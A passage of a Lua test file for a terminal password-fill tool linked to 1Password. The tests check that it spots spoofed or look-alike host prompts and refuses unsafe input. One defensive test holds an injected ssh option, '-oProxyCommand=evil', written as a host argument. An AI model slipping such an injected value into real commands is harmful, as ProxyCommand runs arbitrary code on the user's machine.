  check("context long key path: still this ssh's own key", c.conflict, nil)
  check("context long key path: named after the whole file name", c.host, "deploy_ed25519")
  w.ps = "ssh -i " .. deep .. " -i " .. deep .. ".old deploy@alpha.example.com"
  c = context_of(w)
  check("context long key path, two keys it could be: no conflict", c.conflict, nil)
  check("context long key path, two keys it could be: no name", c.host, nil)
  w.ps = "ssh -i /other/place/id_ed25519 deploy@alpha.example.com"
  check("context long key path of another key: flagged", context_of(w).conflict ~= nil, true)
  -- in a jump chain the key has to be one of the ssh that is reading
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 60 }, ps = "ssh -i /k/target_key -J ops@jump.example.com deploy@target.internal",
        job = { "/usr/bin/ssh -l ops -i /k/jump_key -W [target.internal]:22 jump.example.com" },
        text = "Enter passphrase for key '/k/target_key': ", reading = 2 }
  check("context key passphrase, the other ssh's key: flagged", context_of(w).conflict,
    "The prompt names a key file this ssh was not started with")
  w.reading = 1
  c = context_of(w)
  check("context key passphrase, the reading ssh's key: no conflict", c.conflict, nil)
  check("context key passphrase, the reading ssh's key: doubt names its host", c.doubt,
    "Check who requested the key passphrase. It could be ssh or target.internal")

  c = context_of({ mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@alpha.example.com",
                   text = "Enter PIN for ED25519-SK key /Users/me/.ssh/id_sk: " })
  check("context PIN prompt: flagged", c.conflict, "The prompt asks for a PIN, not a login password")

  -- ssh-add talks to no server: its words are its own
  c = context_of({ mode = HIDDEN, fg = { name = "ssh-add", pid = 9 }, ps = "ssh-add /Users/me/.ssh/id_work",
                   text = "Enter passphrase for /Users/me/.ssh/id_work: " })
  check("context ssh-add: service", c.service, "ssh-key")
  check("context ssh-add: named after the key", c.host, "id_work")
  check("context ssh-add: no doubt", c.doubt, nil)
  check("context ssh-add: no conflict", c.conflict, nil)
  check("context ssh-add: title", M.title("password", c, false), "Type passphrase for the ssh key id_work")
  c = context_of({ mode = HIDDEN, fg = { name = "ssh-add", pid = 9 }, ps = "ssh-add -c /Users/me/.ssh/id_work",
                   text = "Bad passphrase, try again for /Users/me/.ssh/id_work (will confirm each use): " })
  check("context ssh-add, second try: the same key", c.host, "id_work")

  -- a session on another Rex server: the command line can't be read from here
  w = { mode = RAW, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@x", text = "Password: " }
  c = context_of(w, { server = "devbox" })
  check("context remote Rex server: no commands are run", #w.execs, 0)
  check("context remote Rex server: service", c.service, "ssh")
  check("context remote Rex server, bare prompt: no conflict", c.conflict, nil)
  w.text = "deploy@prod-db.example.com's password: "
  c = context_of(w, { server = "devbox" })
  check("context remote Rex server, the prompt names a host: flagged", c.conflict,
    "Rex can't see where this ssh goes, but the prompt names prod-db.example.com")
  check("context remote Rex server: still no commands", #w.execs, 0)
  w = { mode = HIDDEN, fg = { name = "sudo", pid = 9 }, ancestors = { { name = "zsh", user = "me" } }, text = "Password:" }
  c = context_of(w, { server = "devbox" })
  check("context remote Rex server, sudo: the host is that server", c.host, "devbox")

  -- the job can't be listed (ps gave no answer): what the prompt says about a host is unchecked
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh deploy@prod-db.example.com", ps_fails = true,
        text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("context unreadable job, ssh, the prompt names a host: flagged", c.conflict,
    "Rex can't see where this ssh goes, but the prompt names prod-db.example.com")
  check("context unreadable job: no job key", c.job_key, nil)
  w.text = "Enter passphrase for key '/Users/me/.ssh/id_ed25519': "
  check("context unreadable job, a key passphrase: flagged", context_of(w).conflict,
    "Rex can't check the key file this prompt names")
  w.text = "Password: "
  c = context_of(w)
  check("context unreadable job, bare prompt: no conflict", c.conflict, nil)
  check("context unreadable job, bare prompt: no host", c.host, nil)
  c = context_of({ mode = HIDDEN, fg = { name = "git", pid = 9 }, ps = "git push", ps_fails = true,
                   text = "Password for 'https://octo@github.com': " })
  check("context unreadable job, another program: doubt", c.doubt, "Rex can't check which program is asking in this pane")
  check("context unreadable job, another program: no conflict", c.conflict, nil)

  -- kinit's prompt has the shape of an ssh prompt; curl says who but not where
  c = context_of({ mode = HIDDEN, fg = { name = "kinit", pid = 7 }, ps = "kinit alice@EXAMPLE.COM",
                   text = "alice@EXAMPLE.COM's password: " })
  check("context kinit service", c.service, "kerberos")
  check("context kinit title", M.title("password", c, false), "Type password for kerberos alice@example.com")
  check("context kinit: no conflict", c.conflict, nil)
  c = context_of({ mode = HIDDEN, fg = { name = "curl", pid = 8 }, ps = "curl -u bob https://api.example.com",
                   text = "Enter host password for user 'bob':" })
  check("context curl title", M.title("password", c, false), "Type password for user bob inside curl")
  c = context_of({ mode = HIDDEN, fg = { name = "make", pid = 8 }, ps = "make deploy", text = "Password: " })
  check("context a prompt nobody is named in: title says which program it is in", M.title("password", c, false),
    "Type password inside make")

  -- database clients: the words of the prompt name no program, the program in front does
  c = context_of({ mode = HIDDEN, fg = { name = "psql", pid = 8 }, ps = "psql -h db1.staging.internal -U app_rw app",
                   text = "Password for user app_rw: " })
  check("context psql: service from the program", c.service, "postgres")
  check("context psql: host from its command line", c.host, "db1.staging.internal")
  check("context psql: vouched", c.vouched, true)
  c = context_of({ mode = HIDDEN, fg = { name = "wget", pid = 8 }, ps = "wget --ask-password --user app https://x.example",
                   text = "Password for user app: " })
  check("context wget asks like psql: no service", c.service, nil)
  c = context_of({ mode = HIDDEN, fg = { name = "zip", pid = 8 }, ps = "zip -e a.zip a", text = "Enter password: " })
  check("context zip asks like mysql: no service", c.service, nil)
  c = context_of({ mode = HIDDEN, fg = { name = "mysql", pid = 8 }, ps = "mysql -u root -p", text = "Enter password: " })
  check("context mysql: service from the program", c.service, "mysql")
  check("context mysql without a host: no host", c.host, nil)
  check("context mysql: user from its command line", c.user, "root")

  -- docker login without a registry is Docker Hub, whatever address the item was saved under
  c = context_of({ mode = HIDDEN, fg = { name = "docker", pid = 8 }, ps = "docker login -u octo", text = "Password: " })
  check("context docker hub: host", c.host, "docker.com")
  check("context docker hub: place", c.place, "Docker Hub")
  check("context docker hub: any docker.com address counts", c.wide and table.concat(c.wide, ","), "docker.com,docker.io")
  check("context docker hub: title", M.title("password", c, false), "Type password for octo at Docker Hub")
  c = context_of({ mode = HIDDEN, fg = { name = "docker", pid = 8 }, ps = "docker login ghcr.io -u octo", text = "Password: " })
  check("context docker, another registry: host", c.host, "ghcr.io")
  check("context docker, another registry: no place", c.place, nil)

  -- an option that looks like a host never reaches ssh -G
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 9 }, ps = "ssh -- -oProxyCommand=evil", text = "Password: " }
  context_of(w)
  check("context: a host that starts with a dash never reaches ssh -G", table.concat(w.execs, "\n"):find("/usr/bin/ssh", 1, true), nil)

  -- ssh started by another program: git, rsync, a deploy script. The prompt is ssh's, the
  -- program in front is not.
  w = { mode = HIDDEN, fg = { name = "git", pid = 20 }, ps = "git clone ssh://git@hostile.example/repo.git",
        job = { "/usr/bin/ssh -o SendEnv=GIT_PROTOCOL git@hostile.example git-upload-pack '/repo.git'" },
        text = "(git@hostile.example) deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("context ssh under git, prompt names another host: flagged", c.conflict,
    "The ssh that git started goes to hostile.example, but the prompt names prod-db.example.com")
  check("context ssh under git: the real destination is kept", c.dest, "hostile.example")
  w.text = "git@hostile.example's password: "
  c = context_of(w)
  check("context ssh under git, prompt names its host: no conflict", c.conflict, nil)
  check("context ssh under git: host", c.host, "hostile.example")
  check("context ssh under git: user from the prompt", c.user, "git")
  -- a prompt that names nobody is ssh's question once that ssh is seen reading it
  w.text = "Password: "
  c = context_of(w)
  check("context ssh under git, bare prompt, ssh is reading: its host", c.host, "hostile.example")
  check("context ssh under git, bare prompt, ssh is reading: no conflict", c.conflict, nil)
  w.reading, w.stdin = false, "->0x1" -- git talks to its ssh through pipes
  c = context_of(w)
  check("context ssh under git, bare prompt, nobody seen reading: no host is guessed", c.host, nil)
  check("context ssh under git, bare prompt, nobody seen reading: no conflict", c.conflict, nil)
  w.text = "[sudo] password for deploy: "
  c = context_of(w)
  check("context ssh under git, a sudo prompt, nobody seen reading: no host is guessed", c.host, nil)
  check("context ssh under git, a sudo prompt, nobody seen reading: no conflict", c.conflict, nil)
  w.reading = nil
  check("context ssh under git, a sudo prompt, ssh is reading: flagged", context_of(w).conflict,
    "The ssh that git started is asking, but the prompt reads like sudo")
  w.text = "Enter passphrase for key '/somewhere/else/id_rsa': "
  check("context ssh under git, a key it was not started with: flagged", context_of(w).conflict ~= nil, true)

  -- scp starts its ssh with -oRemoteCommand=none: that is no command
  w = { mode = HIDDEN, fg = { name = "scp", pid = 25 }, ps = "scp notes.txt deploy@web1.example.com:/tmp/",
        job = { "/usr/bin/ssh -x -oPermitLocalCommand=no -oClearAllForwardings=yes -oRemoteCommand=none -oRequestTTY=no -oForwardAgent=no -l deploy -s -- web1.example.com sftp" },
        text = "deploy@web1.example.com's password: ", reading = 2 }
  c = context_of(w)
  check("context scp: no conflict", c.conflict, nil)
  check("context scp: no doubt", c.doubt, nil)
  check("context scp: host", c.host, "web1.example.com")

  -- a deploy script that runs ssh, resolved through the ssh config
  w = { mode = HIDDEN, fg = { name = "bash", pid = 30 }, ps = "bash ./deploy.sh",
        job = { "ssh -o BatchMode=no deploy@prod-db uptime" },
        sshg = "host prod-db\nuser deploy\nhostname prod-db.example.com\n",
        text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("context ssh under a script: no conflict", c.conflict, nil)
  check("context ssh under a script: the real host", c.host, "prod-db.example.com")
  check("context ssh under a script: the typed name", c.alias, "prod-db")
  check("context ssh under a script: job key", c.job_key, "30,31")

  -- no ssh in the job: the program in front is the one asking, and its claim is unverified
  c = context_of({ mode = HIDDEN, fg = { name = "python3.15", pid = 40 }, ps = "python3 tool.py",
                   job = { "sleep 30" }, text = "deploy@prod-db.example.com's password: " })
  check("context no ssh in the job: no conflict", c.conflict, nil)
  check("context no ssh in the job: unverified", c.unverified, true)
  check("context no ssh in the job: discard claimed host", c.host, nil)

  -- an ssh whose command line can't be read to a host
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 50 }, ps = "ssh -o ProxyCommand=nc %h %p shared-dev",
        text = "deploy@prod-db.example.com's password: " }
  c = context_of(w)
  check("context unreadable ssh, prompt names a host: flagged", c.conflict,
    "Rex can't tell where this ssh goes, but the prompt names prod-db.example.com")
  w.text = "Password: "
  c = context_of(w)
  check("context unreadable ssh, bare prompt: no host", c.host, nil)
  check("context unreadable ssh, bare prompt: no conflict", c.conflict, nil)

  -- sudo in front of ssh: Rex names the ssh, the job is led by sudo
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 70 }, pgid = 68, leader = "sudo ssh deploy@prod-db.example.com",
        ps = "ssh deploy@prod-db.example.com", text = "deploy@prod-db.example.com's password: ", unseen = true }
  c = context_of(w)
  check("context ssh that is not the job's leader: host", c.host, "prod-db.example.com")
  check("context ssh that is not the job's leader: the job was listed by its group", w.execs[2],
    "/bin/ps -o pid=,ppid=,stat=,args= -g 68")
  check("context ssh run by root: sudo only waits, the ssh is the one that can get the answer", c.standing, "|70||")
  check("context ssh run by root, so its files can't be seen: still its host", c.vouched, true)

  -- a script around an ssh session: inside the session nothing is guessed, claims are checked
  w = { mode = RAW, fg = { name = "bash", pid = 80 }, ps = "bash ./connect.sh",
        job = { "ssh deploy@bastion.example.com" }, text = "[sudo] password for deploy: " }
  local snap
  c, snap = context_of(w)
  check("context script around a session: the terminal is raw, not a shell prompt", snap.tier, "raw")
  check("context script around a session: no host is guessed", c.host, nil)
  check("context script around a session: not a lone shell", c.shell_alone, nil)
  w.text = "deploy@db7.internal's password: "
  check("context script around a session, prompt names another host: flagged", context_of(w).conflict,
    "The ssh that bash started goes to bastion.example.com, but the prompt names db7.internal")
  w.text = "deploy@bastion.example.com's password: "
  c = context_of(w)
  check("context script around a session, prompt names its host: no conflict", c.conflict, nil)
  check("context script around a session, prompt names its host: no doubt", c.doubt, nil)

  -- tmux, screen, mosh, docker exec: Rex sees only the program in front, and a host on screen
  -- is the word of whatever printed it
  for _, program in ipairs({ "tmux", "screen", "mosh-client", "telnet", "kubectl" }) do
    w = { mode = RAW, fg = { name = program, pid = 90 }, ps = program .. " something",
          text = "deploy@prod-db.example.com's password: " }
    c = context_of(w)
    check("context inside " .. program .. ": doubt", c.doubt, "Rex can't tell which machine is asking")
    check("context inside " .. program .. ": no conflict", c.conflict, nil)
    check("context inside " .. program .. ": the host is kept for ordering", c.host, "prod-db.example.com")
    w.text = "[sudo] password for deploy: "
    c = context_of(w)
    check("context inside " .. program .. ", a prompt without a host: no doubt", c.doubt, nil)
    check("context inside " .. program .. ", a prompt without a host: no host", c.host, nil)
  end
  c = context_of({ mode = RAW, fg = { name = "docker", pid = 90 }, ps = "docker exec -it box sh",
                   text = "root@db1.internal's password: " })
  check("context inside docker exec: doubt", c.doubt, "Rex can't tell which machine is asking")

  -- a shell alone in its job is at its own prompt, whatever it did to the terminal
  c, snap = context_of({ mode = RAW, fg = { name = "ksh", pid = 95 }, ps = "-ksh", text = "$ " })
  check("context lone shell with Ctrl-C handling off: tier", snap.tier, "raw")
  check("context lone shell with Ctrl-C handling off: seen as a shell", c.shell_alone, true)
end

-- read_secret --------------------------------------------------------------------------------
do
  local none = { exec = function() error("op must not run here") end }
  local v, err = M.read_secret(none, "op", { id = "x", category = "LOGIN", additional_information = "octo\3echo hi\r" }, "username")
  check("username with control characters is refused", v, nil)
  check("username refusal says why", err, "That value has characters that can't be typed into a terminal")
  check("plain username of a login", (M.read_secret(none, "op", { id = "x", category = "LOGIN", additional_information = "octo" }, "username")), "octo")

  local calls = {}
  local function env_with(answer)
    calls = {}
    return { exec = function(argv, opts)
      calls[#calls + 1] = table.concat(argv, " ")
      return answer(argv, #calls)
    end }
  end
  local server = { id = "srv1", category = "SERVER", additional_information = "deploy", vault = { id = "v1" } }
  v = M.read_secret(env_with(function() return ran("deploy") end), "op", server, "username")
  check("username of a server item is read from its field", v, "deploy")
  check("username read asks only for that field", calls[1], "op read --no-newline op://v1/srv1/username")
  v, err = M.read_secret(env_with(function() return broke("[ERROR] 'username' isn't a field in the \"x\" item") end), "op", server, "username")
  check("item without a username", err, "That item has no username")

  v, err = M.read_secret(env_with(function() return broke('[ERROR] item "x" doesn\'t contain any OTP-type fields') end),
    "op", server, "otp")
  check("item without a one-time code", err, "That item has no one-time code")
  v = M.read_secret(env_with(function() return ran("123456\n") end), "op", server, "otp")
  check("one-time code loses its line break", v, "123456")

  v, err = M.read_secret(env_with(function() return broke("[ERROR] authorization prompt dismissed, please try again") end),
    "op", server, "password")
  check("refused approval: message", err, "1Password approval was cancelled")
  check("refused approval: op is not asked a second time", #calls, 1)

  -- the item's name is quoted in the error and may hold any word
  v = M.read_secret(env_with(function(argv, n)
    if n == 1 then return broke("[ERROR] could not read secret: 'password' isn't a field in the \"Slack sign in (locked)\" item") end
    return ran('{"fields":[{"id":"notes","type":"STRING","purpose":"NOTES","value":"n"},{"id":"c","type":"CONCEALED","value":"tok-1"},{"id":"p","type":"CONCEALED","purpose":"PASSWORD","value":"real-pw"}]}')
  end), "op", server, "password")
  check("no field called password: the password field is used", v, "real-pw")
  check("no field called password: two op calls", #calls, 2)
  check("the password reference holds ids only", calls[1], "op read --no-newline op://v1/srv1/password")

  v, err = M.read_secret(env_with(function() return ran(string.rep("x", 1200)) end), "op", server, "password")
  check("a value longer than a terminal line is refused", err, "That value is too long to type at a terminal prompt")
  v, err = M.read_secret(env_with(function() return ran("line1\nline2") end), "op", server, "password")
  check("a value with a line break inside is refused", v, nil)
  v = M.read_secret(env_with(function() return ran("pw\n") end), "op", server, "password")
  check("one trailing line break is dropped", v, "pw")
  local seen
  M.read_secret({ exec = function(argv, opts) seen = opts; return ran("pw") end }, "op", server, "password")
  check("op gets an empty standard input", seen.stdin, "")
end

-- with_clock ---------------------------------------------------------------------------------
do
  local t, got, terminal_calls = 0, nil, 0
  local env = M.with_clock({
    now = function() return t end,
    exec = function(argv, opts) got = opts.timeout; t = t + 5; return ran("") end,
    pick = function() t = t + 100; return "ok" end,
    call = function() terminal_calls = terminal_calls + 1; return "answered" end,
  })
  env.exec({ "x" }, { timeout = 22 })
  check("clock: a short command keeps its own timeout", got, 22)
  env.pick({})
  env.exec({ "x" }, { timeout = 22 })
  check("clock: time spent choosing does not count", got, 22)
  env.exec({ "x" }, { timeout = 22 })
  check("clock: a command is held to the time that is left", got, 17)
  check("clock: a call to the terminal goes through while there is time", (env.call("x", "input_mode", {})), "answered")
  t = t + 16.5
  local calls_before = t
  local r = env.exec({ "x" }, { timeout = 3 })
  check("clock: nothing is started with less than a second left", r.out_of_time, true)
  check("clock: and no command ran", t, calls_before)
  local answer, why = env.call("x", "input_mode", {})
  check("clock: no call to the terminal is started then either", tostring(answer) .. "/" .. tostring(why), "nil/out of time")
  check("clock: and the terminal was not asked", terminal_calls, 1)
end

-- a pane that does not answer is asked once, not three times
do
  local t, calls = 0, 0
  local env = M.with_clock({
    now = function() return t end,
    exec = function() return ran("") end,
    pick = function() return "ok" end,
    call = function()
      calls = calls + 1
      t = t + 4
      return nil, "timeout"
    end,
  })
  local snap = M.snapshot(env, "b")
  check("snapshot: a pane that does not answer is asked once", calls, 1)
  check("snapshot: and its state is unknown", snap.tier, "unknown")
  -- a quick "no" is not a slow pane: the other two questions are still asked
  t, calls = 0, 0
  env = M.with_clock({ now = function() return t end, exec = function() return ran("") end,
                       pick = function() return "ok" end, call = function() calls = calls + 1 end })
  M.snapshot(env, "b")
  check("snapshot: a pane that answers at once is asked everything", calls, 3)
end

-- run: the whole action against the stand-ins ----------------------------------------------------
-- R1. the local ssh client asks for its own host: one Return fills it
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 501 }, ps = "ssh deploy@prod-db.example.com",
              text = "Last login: today\ndeploy@prod-db.example.com's password: ",
              op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R1 typed", out.typed, true)
  check("R1 one list, no questions", #w.picks, 1)
  check("R1 title", w.picks[1].title, "Type password for ssh deploy@prod-db.example.com")
  check("R1 first row", w.picks[1].items[1].title, "Production DB host")
  check("R1 only the item for this host is marked", labels(w.picks[1]), "match,-,-,-,-,-")
  check("R1 what was typed", w.writes[1], "S3cr3t-prod-db!\r")
  check("R1 remembered for this host", read_file(STATE):find("password|ssh|deploy|prod-db.example.com", 1, true) ~= nil, true)
  local signed_out, typed_at
  for i, event in ipairs(w.events) do
    if event:find(" signout", 1, true) then signed_out = i end
    if event == "call write" then typed_at = i end
  end
  check("R1 the op session is ended", signed_out ~= nil, true)
  check("R1 and before anything is typed", signed_out ~= nil and typed_at ~= nil and signed_out < typed_at, true)
  check("R1 the secret is on no command line", table.concat(w.execs, "\n"):find("S3cr3t", 1, true), nil)
  check("R1 the result holds no secret", tostring(out.item) .. tostring(out.kind), "Production DB hostpassword")

  -- the same prompt later, in a new ssh: the remembered item is first
  w.fg = { name = "ssh", pid = 777 }
  M.run(ctx, world(w))
  check("R1b remembered item is first", w.picks[1].items[1].detail, "last used")
end

-- R2. a server words its prompt like another host's: ask first, mark nothing, remember nothing
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 502 }, ps = "ssh shared-dev.example.net",
              text = "(me@shared-dev.example.net) deploy@prod-db.example.com's password: ",
              op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R2 Return alone types nothing", out.typed, false)
  check("R2 asked first", w.picks[1].title, "Check this prompt before filling")
  check("R2 cancel is the first row", w.picks[1].items[1].id, "cancel")
  check("R2 the reason is shown", w.picks[1].items[1].subtitle,
    "This ssh goes to shared-dev.example.net, but the prompt names prod-db.example.com")
  check("R2 1Password was not asked", op_calls(w), 0)

  w.choose = function(request, n)
    if n == 1 then return "go" end
    return first_row(request)
  end
  out = M.run(ctx, world(w))
  check("R2b after a yes, Return on the list still types nothing", out.typed, false)
  check("R2b the title names the real destination", w.picks[2].title,
    "Type password for ssh me@shared-dev.example.net")
  check("R2b the question said what will happen", w.picks[1].items[2].subtitle,
    "It will be typed into the ssh to shared-dev.example.net")
  check("R2b first row is the notice", w.picks[2].items[1].title, "No sure match for this prompt")
  check("R2b nothing is marked", labels(w.picks[2]), "-,-,-,-,-,-,-")
  check("R2b the op session is ended", w.execs[#w.execs]:find("signout", 1, true) ~= nil, true)

  w.choose = function(request, n)
    if n == 1 then return "go" end
    return titled("Production DB host")(request)
  end
  out = M.run(ctx, world(w))
  check("R2c a deliberate pick is typed", out.typed, true)
  check("R2c and not remembered", read_file(STATE), "")
end

-- R3. a look-alike host name: nothing is marked and Return types nothing
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 503 }, ps = "ssh deploy@prod-db.attacker.example",
              text = "deploy@prod-db.attacker.example's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R3 Return alone types nothing", out.typed, false)
  check("R3 nothing was typed", #w.writes, 0)
  check("R3 first row says so", w.picks[1].items[1].title, "No sure match for prod-db.attacker.example")
  check("R3 the real host's item is below, unmarked", w.picks[1].items[2].title .. "/" .. tostring(w.picks[1].items[2].detail),
    "Production DB host/nil")
end

-- R4. local sudo: no host to go by, so the first pick is by hand and later ones are one Return
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "sudo", pid = 504 }, ancestors = { { name = "zsh", user = "me" } },
              text = "Password:", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R4 Return alone types nothing the first time", out.typed, false)
  check("R4 first row", w.picks[1].items[1].title, "No sure match for this prompt")
  check("R4 title", w.picks[1].title, "Type password for sudo user me")
  w.choose = titled("MacBook login")
  out = M.run(ctx, world(w))
  check("R4b picked by hand", w.writes[1], "mac-login-pw\r")
  w.fg = { name = "sudo", pid = 505 }
  w.choose = first_row
  out = M.run(ctx, world(w))
  check("R4c next time it is the first row", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "MacBook login/last used")
  check("R4c and Return types it", w.writes[1], "mac-login-pw\r")
end

-- R5. inside an ssh session: a remote sudo prompt, a second request, and a rejected password
do
  reset()
  local w = { mode = RAW, fg = { name = "ssh", pid = 506 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db:~$ sudo systemctl restart big\n[sudo] password for deploy: ",
              op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R5 Return alone is inert", out.typed, false)
  check("R5 the title warns first", w.picks[1].title, "Can't verify this prompt. Type password for sudo deploy@prod-db.example.com")
  check("R5 first row is a notice", w.picks[1].items[1].id, "op_fill:none")
  w.choose = titled("Production DB host")
  check("R5 explicit selection works", M.run(ctx, world(w)).typed, true)
  check("R5 no remote memory", read_file(STATE), "")
  w.choose = first_row

  -- nothing was printed since: the prompt was already answered
  out = M.run(ctx, world(w))
  check("R5b a second request asks first", w.picks[1].title, "Already typed here, and nothing was printed since")
  check("R5b cancel is the first row, so nothing is typed", out.typed, false)
  check("R5b 1Password was not asked", op_calls(w), 0)

  -- the far side rejected it and asks again
  w.text = w.text .. "\nSorry, try again.\n[sudo] password for deploy: "
  out = M.run(ctx, world(w))
  check("R5c the rejected item is not offered first", w.picks[1].items[1].title, "The last item may have been rejected")
  local tried_row
  for _, row in ipairs(w.picks[1].items) do
    if row.title == "Production DB host" then tried_row = row end
  end
  check("R5c it is marked as just tried", tried_row and tried_row.detail, "just tried")
  check("R5c and forgotten", read_file(STATE):find("srv1aaaa", 1, true), nil)

  -- a later sudo in the same session is a new prompt, not a repeat
  reset()
  w.text = "deploy@prod-db:~$ sudo true\n[sudo] password for deploy: "
  M.run(ctx, world(w))
  w.text = w.text .. "\ndeploy@prod-db:~$ sudo systemctl stop big\n[sudo] password for deploy: "
  out = M.run(ctx, world(w))
  check("R5d a later prompt still needs a manual pick", out.typed, false)
  check("R5d no remembered item", w.picks[1].items[1].detail, nil)
end

-- R6. inside an ssh session, a bare "Password:" could be anything: typed, but not remembered
do
  reset()
  local w = { mode = RAW, fg = { name = "ssh", pid = 507 }, ps = "ssh deploy@bastion.example.com",
              text = "deploy@bastion:~$ su -\nPassword: ", op = fake_op(ITEMS_JSON), choose = titled("MacBook login") }
  local out = M.run(ctx, world(w))
  check("R6 typed", out.typed, true)
  check("R6 the title says where, not who", w.picks[1].title, "Can't verify this prompt. Type password inside ssh deploy@bastion.example.com")
  check("R6 not remembered under the login's name", read_file(STATE), "")
end

-- R7. inside an ssh session with no prompt on screen: ask first, cancel first
do
  reset()
  local w = { mode = RAW, fg = { name = "ssh", pid = 508 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db:~/src/password-reset$ ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R7 nothing typed", out.typed, false)
  check("R7 asked", w.picks[1].title, "Rex can't confirm this is a password prompt")
  check("R7 cancel first", w.picks[1].items[1].id, "cancel")
  w.text = "deploy@prod-db ~/src/password-reset> "
  out = M.run(ctx, world(w))
  check("R7b a fish prompt with a password word is not a prompt either", w.picks[1].title, "Rex can't confirm this is a password prompt")
end

-- R8. shell, echoing prompt, and a block that is not a terminal: refuse before asking 1Password
do
  reset()
  local w = { mode = { echo = false, canonical = false, signals = true }, fg = { name = "zsh", pid = 509 },
              text = "me@mac ~ % ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R8 shell: nothing typed", out.typed, false)
  check("R8 shell: headline", w.picks[1].title, "Nothing was typed")
  check("R8 shell: says why", w.picks[1].items[1].title, "This is a shell prompt, not a password prompt")
  check("R8 shell: no commands at all", #w.execs, 0)

  w = { mode = ECHO, fg = { name = "python3", pid = 510 }, text = "Password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R8 echo: nothing typed", out.typed, false)
  check("R8 echo: says why", w.picks[1].items[1].title, "This prompt shows what is typed")
  check("R8 echo: 1Password was not asked", op_calls(w), 0)

  w = { dead = true, op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R8 not a terminal: one message", #w.picks, 1)
  check("R8 not a terminal: says why", w.picks[1].items[1].title, "Rex can't read the focused pane as a terminal")
  check("R8 not a terminal: no commands", #w.execs, 0)

  local ok = pcall(M.run, { block_id = "block:test", origin = "cli" }, world({ op = fake_op(ITEMS_JSON), choose = first_row }))
  check("R8 a start that reports origin cli is refused", ok, false)
  reset({ allow_cli = true })
  w = { mode = { echo = false, canonical = false, signals = true }, fg = { name = "zsh", pid = 509 }, text = "% ",
        op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run({ block_id = "block:test", origin = "cli" }, world(w))
  check("R8 with allow_cli it runs", type(out), "table")
end

-- R9. usernames and one-time codes at echoing prompts
do
  reset()
  local w = { mode = ECHO, fg = { name = "git", pid = 511 }, text = "Username for 'https://github.com': ",
              op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R9 username typed", w.writes[1], "octo\r")
  check("R9 kind", out.kind, "username")
  check("R9 no secret was asked for", table.concat(w.execs, "\n"):find("/password", 1, true), nil)
  check("R9 nothing was revealed", table.concat(w.execs, "\n"):find("--reveal", 1, true), nil)

  reset()
  w = { mode = ECHO, fg = { name = "python3", pid = 512 }, text = "Verification code: ",
        op = fake_op(ITEMS_JSON), choose = titled("GitHub") }
  out = M.run(ctx, world(w))
  check("R9 code typed", w.writes[1], "123456\r")
  check("R9 code kind", out.kind, "otp")

  -- a hidden prompt for a code gets a code, not the password
  reset()
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 513 }, ps = "ssh octo@github.com",
        text = "(octo@github.com) Verification code: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R9 hidden code prompt: title", w.picks[1].title, "Type one-time code for ssh octo@github.com")
  check("R9 hidden code prompt: the code is typed", w.writes[1], "123456\r")
end

-- R10. every way out ends the op session when lock_after_fill is on
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 514 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON),
              choose = function() return nil, "cancelled" end }
  local out = M.run(ctx, world(w))
  check("R10 cancelled at the list", out.reason, "cancelled")
  check("R10 cancelled: signed out", w.execs[#w.execs]:find("signout", 1, true) ~= nil, true)

  -- the prompt goes away while the list is open
  w.choose = function(request, n)
    if n == 1 then
      w.mode = { echo = false, canonical = false, signals = true }
      w.fg = { name = "zsh", pid = 400 }
      w.text = w.text .. "\nme@mac ~ % "
      return request.items[1].id
    end
    return "ok"
  end
  out = M.run(ctx, world(w))
  check("R10 prompt changed: nothing typed", #w.writes, 0)
  check("R10 prompt changed: says why", w.picks[2].items[1].title, "The prompt changed while you were choosing")
  check("R10 prompt changed: signed out", table.concat(w.execs, "\n"):find("signout", 1, true) ~= nil, true)

  -- the same prompt printed again while choosing is a different prompt
  reset()
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 515 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON) }
  w.choose = function(request, n)
    if n == 1 then
      w.text = w.text .. "\nPermission denied, please try again.\ndeploy@prod-db.example.com's password: "
      return request.items[1].id
    end
    return "ok"
  end
  out = M.run(ctx, world(w))
  check("R10 re-prompt while choosing: nothing typed", #w.writes, 0)

  reset({ lock_after_fill = false })
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 516 }, ps = "ssh deploy@prod-db.example.com",
